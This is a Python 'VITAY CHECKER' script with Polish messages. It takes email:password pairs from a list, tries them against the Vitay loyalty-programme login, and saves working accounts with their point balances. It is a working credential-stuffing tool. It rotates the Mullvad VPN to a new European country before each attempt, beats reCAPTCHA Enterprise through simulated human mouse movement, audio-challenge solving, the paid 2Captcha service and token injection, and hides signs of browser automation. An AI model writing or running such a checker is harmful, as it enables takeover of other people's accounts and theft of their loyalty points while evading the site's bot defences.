import os
import random
import re
import subprocess
import time
from pathlib import Path
from typing import List, Optional, Tuple
from urllib.parse import urlparse, parse_qs

from dotenv import load_dotenv
from patchright.sync_api import sync_playwright, Browser, BrowserContext, Page, Response
from twocaptcha import TwoCaptcha
from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, TimeElapsedColumn

try:
    from pypasser.captcha import recaptcha as pypasser_recaptcha
    from pypasser.exceptions import IpBlock
    PYPASSER_AVAILABLE = True
except ImportError:
    PYPASSER_AVAILABLE = False
    IpBlock = Exception

load_dotenv()

TWOCAPTCHA_API_KEY = os.getenv("2CAPTCHA_KEY", "")

LOGIN_URL = "https://program.vitay.pl/logowanie.html"
POINTS_URL = "https://program.vitay.pl/moje-konto.html"

INPUT_EMAIL_SELECTOR = "#tbLogin"
INPUT_PASSWORD_SELECTOR = "#tbPassword"
SUBMIT_BUTTON_SELECTOR = 'input[type="submit"][value="Zaloguj"]'
ERROR_MESSAGE_SELECTOR = "#ctl00_ctl00_cphMain_cphMain_divErrorMessage"
POINTS_TOPBAR_SELECTOR = "#spanUserPoints"
POINTS_BIG_SELECTOR = "div.points"

HEADLESS = True
SLOW_MO_MS = 50
VIEWPORT_WIDTH = 1920
VIEWPORT_HEIGHT = 1400

KILL_COOKIE_BANNER_SCRIPT = """
(() => {
    try {
        document.cookie = "CookieConsent={stamp:'abc123',necessary:true,preferences:true,statistics:true,marketing:true,method:'implied',ver:1,utc:1700000000,region:'pl'};path=/;domain=.vitay.pl;max-age=31536000";
        document.cookie = "CookieConsent={stamp:'abc123',necessary:true,preferences:true,statistics:true,marketing:true,method:'implied',ver:1,utc:1700000000,region:'pl'};path=/;max-age=31536000";
    } catch(e) {}
    const kill = () => {
        ['CybotCookiebotDialog','CybotCookiebotDialogBodyUnderlay','CybotCookiebotDialogBody','onetrust-banner-sdk','onetrust-consent-sdk'].forEach(id => {
            const el = document.getElementById(id); if (el) el.remove();
        });
        document.querySelectorAll('[id*="Cookiebot"],[id*="cookie-banner"],[id*="cookie-consent"],[class*="cookie-banner"],[class*="cookie-consent"]').forEach(el => {
            try { el.remove(); } catch(e) {}
        });
    };
    const start = () => {
        kill();
        new MutationObserver(kill).observe(document.documentElement, {childList: true, subtree: true});
        setInterval(kill, 200);
    };
    if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', start);
    else start();
})();
"""

EUROPEAN_LOCATIONS = [
    "pl", "de", "cz", "sk", "at", "hu", "lv", "ee",
    "nl", "be", "fr", "dk", "se", "fi", "no", "ch", "it",
    "es", "pt", "ie", "gb", "ro", "bg", "gr", "hr", "si", "rs",
]

_last_location: Optional[str] = None


def run_mullvad_command(args: List[str], timeout: int = 30) -> Tuple[bool, str]:
    try:
        result = subprocess.run(["mullvad"] + args, capture_output=True, text=True, timeout=timeout, shell=False)
        return result.returncode == 0, ((result.stdout or "") + (result.stderr or "")).strip()
    except Exception as e:
        return False, str(e)


def login_mullvad_account(account_number: str) -> bool:
    print(f"[INFO] Logowanie do konta Mullvad: {account_number[:4]}...")
    ok, out = run_mullvad_command(["account", "login", account_number])
    if not ok:
        ok2, info = run_mullvad_command(["account", "get"])
        if ok2 and account_number in info:
            print("[INFO] Konto Mullvad już zalogowane.")
            return True
        print(f"[ERROR] Logowanie Mullvad: {out}")
        return False
    print("[INFO] Zalogowano do Mullvad.")
    return True


def _pick_country() -> str:
    global _last_location
    choices = [c for c in EUROPEAN_LOCATIONS if c != _last_location] or EUROPEAN_LOCATIONS
    return random.choice(choices)


def switch_mullvad_server() -> bool:
    global _last_location
    loc = _pick_country()
    print(f"[INFO] Przełączanie VPN na: {loc}...")
    ok, out = run_mullvad_command(["relay", "set", "location", loc])
    if not ok:
        print(f"[ERROR] Nie udało się ustawić {loc}: {out}")
        if loc == "pl":
            return False
        ok, out = run_mullvad_command(["relay", "set", "location", "pl"])
        if not ok:
            print(f"[ERROR] Fallback też zawiódł: {out}")
            return False
        loc = "pl"
    ok, out = run_mullvad_command(["connect"])
    if not ok:
        ok2, status = run_mullvad_command(["status"])
        if not (ok2 and "Connected" in status):
            print(f"[ERROR] Połączenie: {out}")
            return False
    print("[INFO] Czekam na stabilizację VPN...")
    time.sleep(6)
    ok, status = run_mullvad_command(["status"])
    _last_location = loc
    if ok and "Connected" in status:
        print(f"[INFO] VPN aktywny ({loc}).")
        return True
    print(f"[WARN] Status VPN: {status}")
    return True


def find_bframe(page: Page):
    for frame in page.frames:
        if "bframe" in frame.url:
            return frame
    return None


def manually_click_audio_button(page: Page) -> bool:
    frame = find_bframe(page)
    if not frame:
        return False
    try:
        btn = frame.locator("#recaptcha-audio-button")
        if btn.count() == 0:
            print("[DEBUG] bframe bez #recaptcha-audio-button.")
            return False
        btn.click(force=True, timeout=5000)
        print("[DEBUG] Ręcznie kliknięto #recaptcha-audio-button.")
        return True
    except Exception as e:
        print(f"[WARN] manual audio click: {type(e).__name__}: {e}")
        return False


def audio_challenge_is_open(page: Page) -> bool:
    frame = find_bframe(page)
    if not frame:
        return False
    try:
        return frame.locator("#audio-source").count() > 0 or frame.locator("#audio-response").count() > 0
    except Exception:
        return False


def challenge_is_visible(page: Page) -> bool:
    return find_bframe(page) is not None


def wait_for_captcha_ready(page: Page) -> bool:
    try:
        page.wait_for_selector(".g-recaptcha", timeout=15000)
        page.wait_for_timeout(2500)
        page.wait_for_selector(".g-recaptcha iframe", state="visible", timeout=10000)
        print("[DEBUG] Captcha gotowa.")
        return True
    except Exception as e:
        print(f"[WARN] wait_for_captcha_ready: {type(e).__name__}: {e}")
        return False


def human_move_and_hover(page: Page, target_x: float, target_y: float):
    start_x = random.randint(100, 1200)
    start_y = random.randint(100, 700)
    page.mouse.move(start_x, start_y)
    time.sleep(random.uniform(0.2, 0.4))

    overshoot_x = target_x + random.uniform(-25, 25) * random.choice([-1, 1])
    overshoot_y = target_y + random.uniform(-12, 12) * random.choice([-1, 1])

    steps = random.randint(20, 32)
    for i in range(steps):
        t = i / steps
        ease = t * t * (3 - 2 * t)
        x = start_x + (overshoot_x - start_x) * ease + random.uniform(-5, 5)
        y = start_y + (overshoot_y - start_y) * ease + random.uniform(-3, 3)
        page.mouse.move(x, y)
        time.sleep(random.uniform(0.008, 0.02))

    page.mouse.move(target_x + random.uniform(-2, 2), target_y + random.uniform(-2, 2))
    time.sleep(random.uniform(0.4, 0.8))


def human_click_checkbox(page: Page) -> bool:
    try:
        iframe = page.locator(".g-recaptcha iframe").first
        if iframe.count() == 0:
            return False
        box = iframe.bounding_box()
        if not box:
            return False
        target_x = box["x"] + 28
        target_y = box["y"] + 28
        human_move_and_hover(page, target_x, target_y)
        page.mouse.click(target_x + random.uniform(-1, 1), target_y + random.uniform(-1, 1))
        print("[DEBUG] Kliknięto checkbox.")
        return True
    except Exception as e:
        print(f"[WARN] human_click_checkbox: {type(e).__name__}: {e}")
        return False


def get_current_response(page: Page) -> str:
    try:
        resp = page.evaluate(
            """() => {
                try {
                    if (window.grecaptcha && window.grecaptcha.enterprise && window.grecaptcha.enterprise.getResponse)
                        return window.grecaptcha.enterprise.getResponse() || '';
                    if (window.grecaptcha && window.grecaptcha.getResponse)
                        return window.grecaptcha.getResponse() || '';
                } catch (e) {}
                const f = document.getElementById('g-recaptcha-response');
                return f ? f.value : '';
            }""",
            isolated_context=False,
        )
        return resp or ""
    except Exception:
        return ""


def solve_with_pypasser_audio(page: Page) -> Optional[str]:
    if not PYPASSER_AVAILABLE:
        return None
    try:
        print("[INFO] PyPasser: audio...")
        result = pypasser_recaptcha.v2.solve(page, attempts=2, timeout=30)
        if result and result.is_solved and result.response_token and len(result.response_token) > 100:
            print(f"[INFO] PyPasser OK ({len(result.response_token)} znaków).")
            return result.response_token
        print("[WARN] PyPasser bez tokenu.")
        return None
    except IpBlock:
        print("[WARN] PyPasser: IpBlock.")
        return None
    except Exception as e:
        print(f"[WARN] PyPasser: {type(e).__name__}: {e}")
        return None


def extract_s_from_iframe(page: Page) -> Optional[str]:
    for frame in page.frames:
        if "recaptcha/enterprise/anchor" in frame.url:
            qs = parse_qs(urlparse(frame.url).query)
            s_values = qs.get("s")
            if s_values:
                return s_values[0]
    return None


def solve_captcha_2captcha(page: Page) -> Optional[str]:
    try:
        widget = page.locator(".g-recaptcha").first
        sitekey = widget.get_attribute("data-sitekey")
        action = widget.get_attribute("data-action") or "login"
        if not sitekey:
            return None
        s_value = extract_s_from_iframe(page)
        payload = {"s": s_value} if s_value else None
        user_agent = page.evaluate("navigator.userAgent")
        clean_ua = re.sub(r"HeadlessChrome?/[\d.]+", "Chrome/128.0.0.0", user_agent)
        solver = TwoCaptcha(TWOCAPTCHA_API_KEY)
        kwargs = dict(sitekey=sitekey, url=page.url, enterprise=1, action=action, userAgent=clean_ua, invisible=0)
        if payload:
            kwargs["enterprisePayload"] = payload
        print("[INFO] 2Captcha: wysyłanie...")
        result = solver.recaptcha(**kwargs)
        token = result.get("code")
        if token and len(token) > 100:
            print(f"[INFO] 2Captcha OK ({len(token)} znaków).")
            return token
        print(f"[ERROR] 2Captcha: {result}")
        return None
    except Exception as e:
        print(f"[ERROR] 2Captcha: {type(e).__name__}: {e}")
        return None


def inject_token(page: Page, token: str):
    page.evaluate(
        """(token) => {
            const field = document.getElementById('g-recaptcha-response');
            if (field) {
                field.style.display = 'block';
                field.value = token;
                field.dispatchEvent(new Event('input', {bubbles: true}));
                field.dispatchEvent(new Event('change', {bubbles: true}));
            }
            const w = document.querySelector('.g-recaptcha');
            const cb = w && w.getAttribute('data-callback');
            if (cb && typeof window[cb] === 'function') { try { window[cb](token); } catch(e) {} }
            try {
                const cfg = window.___grecaptcha_cfg;
                if (cfg && cfg.clients) for (const k in cfg.clients) {
                    const c = cfg.clients[k];
                    for (const cid in c) if (c[cid] && typeof c[cid].callback === 'function') {
                        try { c[cid].callback(token); } catch(e) {}
                    }
                }
            } catch(e) {}
        }""",
        token,
        isolated_context=False,
    )
    print(f"[DEBUG] Token wstrzyknięty ({len(token)} znaków).")


def read_points(page: Page) -> Optional[str]:
    for sel in (POINTS_TOPBAR_SELECTOR, POINTS_BIG_SELECTOR):
        try:
            text = page.inner_text(sel, timeout=2000)
            cleaned = re.sub(r"\D", "", text)
            if cleaned:
                print(f"[DEBUG] Punkty z {sel}: {cleaned}")
                return cleaned
        except Exception:
            pass
    return None


def login_and_get_points(browser: Browser, email: str, password: str) -> Tuple[str, Optional[str]]:
    context: Optional[BrowserContext] = None
    page: Optional[Page] = None
    login_post_status: Optional[int] = None

    try:
        context = browser.new_context(
            ignore_https_errors=True,
            viewport={"width": VIEWPORT_WIDTH, "height": VIEWPORT_HEIGHT},
            user_agent=("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                        "AppleWebKit/537.36 (KHTML, like Gecko) "
                        "Chrome/128.0.0.0 Safari/537.36"),
            locale="pl-PL",
            timezone_id="Europe/Warsaw",
        )
        context.add_init_script(KILL_COOKIE_BANNER_SCRIPT)
        try:
            context.add_cookies([{
                "name": "CookieConsent",
                "value": "{stamp:'abc123',necessary:true,preferences:true,statistics:true,marketing:true,method:'implied',ver:1,utc:1700000000,region:'pl'}",
                "domain": ".vitay.pl",
                "path": "/",
            }])
        except Exception:
            pass

        page = context.new_page()

        def on_response(resp: Response):
            nonlocal login_post_status
            try:
                if resp.request.method == "POST" and resp.url.startswith(LOGIN_URL):
                    login_post_status = resp.status
            except Exception:
                pass

        page.on("response", on_response)

        try:
            page.goto(LOGIN_URL, wait_until="domcontentloaded", timeout=60000)
        except Exception as e:
            return "ERROR", f"Timeout: {type(e).__name__}"

        page.wait_for_timeout(1000)

        for func in ("WebForm_DoPostBackWithOptions", "Page_ClientValidate"):
            try:
                page.wait_for_function(f"typeof {func} === 'function'", timeout=15000)
            except Exception:
                print(f"[WARN] Timeout {func}.")
        try:
            page.wait_for_function("typeof grecaptcha !== 'undefined'", timeout=15000)
        except Exception:
            print("[WARN] Timeout grecaptcha.")

        page.fill(INPUT_EMAIL_SELECTOR, email)
        page.fill(INPUT_PASSWORD_SELECTOR, password)

        if not wait_for_captcha_ready(page):
            return "ERROR", "Captcha nie załadowała się"

        page.evaluate("""() => {
            const w = document.querySelector('.g-recaptcha');
            if (w) w.scrollIntoView({behavior: 'instant', block: 'center'});
        }""")
        page.wait_for_timeout(300)

        human_click_checkbox(page)
        page.wait_for_timeout(3500)

        widget_token = get_current_response(page)
        challenge = challenge_is_visible(page)
        print(f"[DEBUG] getResponse={len(widget_token)} znaków, wyzwanie={challenge}")

        if not (widget_token and len(widget_token) > 100 and not challenge):
            if manually_click_audio_button(page):
                page.wait_for_timeout(1500)
                print(f"[DEBUG] Audio challenge otwarte: {audio_challenge_is_open(page)}")

            token = solve_with_pypasser_audio(page)
            if not token:
                print("[INFO] Fallback 2Captcha.")
                token = solve_captcha_2captcha(page)
            if not token:
                return "ERROR", "Nie udało się rozwiązać wyzwania"
            inject_token(page, token)

        page.wait_for_timeout(500)
        final_token = get_current_response(page)
        print(f"[DEBUG] Token przed submit: {len(final_token)} znaków.")
        if len(final_token) < 100:
            return "ERROR", "Brak tokenu przed submit"

        try:
            with page.expect_navigation(timeout=30000):
                page.click(SUBMIT_BUTTON_SELECTOR)
        except Exception as e:
            print(f"[WARN] Brak nawigacji: {e}")

        page.wait_for_timeout(2000)
        print(f"[DEBUG] POST status={login_post_status}, URL={page.url}")

        for sel in (ERROR_MESSAGE_SELECTOR, "#captchaError"):
            try:
                txt = page.inner_text(sel, timeout=500)
                if txt and txt.strip():
                    print(f"[DEBUG] '{sel}' = '{txt.strip()[:150]}'")
            except Exception:
                pass

        points = read_points(page)
        if points is not None:
            return "SUCCESS", points

        if "logowanie.html" not in page.url:
            try:
                page.goto(POINTS_URL, wait_until="domcontentloaded", timeout=60000)
                page.wait_for_timeout(1000)
                return "SUCCESS", (read_points(page) or "N/A")
            except Exception:
                return "SUCCESS", "N/A"

        return "FAIL", f"Pozostał na logowaniu (POST status={login_post_status})"

    except Exception as e:
        return "ERROR", f"{type(e).__name__}: {str(e)[:300]}"
    finally:
        if context:
            try:
                context.close()
            except Exception:
                pass


def main():
    print("=== VITAY CHECKER ===\n")

    if not TWOCAPTCHA_API_KEY:
        print("[ERROR] Brak klucza 2Captcha. Ustaw 2CAPTCHA_KEY w pliku .env.")
        return

    if not PYPASSER_AVAILABLE:
        print("[WARN] PyPasser niedostępny – tylko 2Captcha.")

    account_number = input("Numer konta Mullvad: ").strip()
    if not account_number or not login_mullvad_account(account_number):
        return

    try:
        lines = [l.strip() for l in Path("passy.txt").read_text(encoding="utf-8").splitlines() if l.strip()]
        accounts = []
        for line in lines:
            if ":" in line:
                e, p = line.split(":", 1)
                accounts.append((e.strip(), p.strip()))
    except FileNotFoundError:
        print("[ERROR] Brak passy.txt.")
        return

    if not accounts:
        print("Brak kont.")
        return

    progress = Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        BarColumn(),
        TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
        TimeElapsedColumn(),
        transient=True,
    )
    task = progress.add_task("Sprawdzanie...", total=len(accounts))
    results, errors = [], []

    with sync_playwright() as p:
        browser = p.chromium.launch(
            headless=HEADLESS,
            slow_mo=SLOW_MO_MS,
            args=[
                "--disable-blink-features=AutomationControlled",
                "--disable-dev-shm-usage",
                "--no-sandbox",
                f"--window-size={VIEWPORT_WIDTH},{VIEWPORT_HEIGHT}",
            ],
        )

        for i, (email, pwd) in enumerate(accounts):
            progress.update(task, description=f"[cyan]VPN: {email}")
            if not switch_mullvad_server():
                errors.append(f"{email} | VPN failed")
                results.append((email, pwd, "ERROR", "VPN failed"))
                progress.update(task, advance=1)
                continue

            progress.stop()
            status, detail = login_and_get_points(browser, email, pwd)
            progress.start()

            results.append((email, pwd, status, detail))
            if status != "SUCCESS":
                errors.append(f"{email} | {status}: {detail}")
            progress.update(task, advance=1, description=f"[cyan]{i+1}/{len(accounts)} | {email}")

        browser.close()

    out = []
    for email, pwd, status, detail in results:
        if status == "SUCCESS":
            out.append(f"{email}:{pwd} | VALUE: {detail}")
        elif status == "FAIL":
            out.append(f"{email}:{pwd} | FAIL")
        else:
            out.append(f"{email}:{pwd} | ERROR")

    Path("checked.txt").write_text("\n".join(out), encoding="utf-8")
    if errors:
        Path("errors.log").write_text("\n".join(errors), encoding="utf-8")
    print("\n✅ Zakończono.")


if __name__ == "__main__":
    main()